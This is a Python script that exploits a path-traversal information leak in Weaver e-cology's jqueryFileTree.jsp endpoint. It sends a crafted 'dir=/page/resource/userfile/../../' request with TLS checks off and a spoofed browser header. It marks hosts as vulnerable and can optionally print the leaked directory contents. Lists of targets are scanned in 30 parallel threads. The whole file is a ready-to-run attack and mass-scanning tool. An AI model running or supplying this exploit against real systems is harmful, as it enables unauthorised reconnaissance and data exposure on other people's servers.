import argparse
import re
import textwrap
from multiprocessing.dummy import Pool
import requests
import warnings
import urllib3
from urllib3.exceptions import InsecureRequestWarning


params = {
    "dir": "/page/resource/userfile/../../"
}

headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:55.0) Gecko/20100101 Firefox/55.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Connection": "Keep-Alive",
    "Accept-Language": "zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3",
    "Accept-Encoding": "gzip, deflate",
    "Upgrade-Insecure-Requests": "1"
}


def main():
    # 关闭警告
    urllib3.disable_warnings(InsecureRequestWarning)
    warnings.filterwarnings("ignore")

    banner = r"""
             __   .__             .__ 
            |__|  |__|    ______  |__|
            |  |  |  |   /  ___/  |  |
            |  |  |  |   \___ \   |  |
        /\__|  |  |__|  /____  >  |__|
        \______|             \/       

            """
    print(banner)

    parser = argparse.ArgumentParser(description='泛微e-cology jqueryFileTree.jsp接口存在敏感信息泄露',
                                     formatter_class=argparse.RawDescriptionHelpFormatter,
                                     epilog=textwrap.dedent("实例：python3 1.py -u http://www.baidu.com"))
    parser.add_argument("-u", "--url", dest="url", help="请输入待检测的URL")
    parser.add_argument("-f", "--file", dest="file", help="请输入一行一个URL的文件地址")
    parser.add_argument("-c", "--content", dest="content", help="输入任意值将输出泄露的敏感数据")

    args = parser.parse_args()

    urls = []  # 空列表，接收文件中的url

    if args.url:
        check(update(args.url),args.content)
    elif args.file:              #批量检测入口
        try:
            with open(args.file, 'r+') as f:
                for i in f:
                    i = i.strip()
                    urls.append(update(i))
            pool = Pool(30)
            pool.map(check, urls)
        except Exception as e:
            print(e)
    else:
        print('请输入参数')


#处理没有协议头的url
def update(domain):
    if 'http' in domain:
        return domain
    else:
        return f'http://{domain}'

#用于检测漏洞
def check(domain,content=None):
    url = f'{domain}/hrm/hrm_e9/orgChart/js/jquery/plugins/jqueryFileTree/connectors/jqueryFileTree.jsp'
    try:
        response = requests.get(url, headers=headers,params=params ,verify=False, timeout=5)
        if '目录' in response.text and response.status_code == 200:
            print(f'[+] {domain} 存在漏洞')
            if content:
                print(f'敏感数据：{response.text}')
        else:
            print(f'[-] {domain} 不存在漏洞')
    except Exception as e:
        print(f'[!] {domain} 检测出现错误')



if __name__ == '__main__':
    main()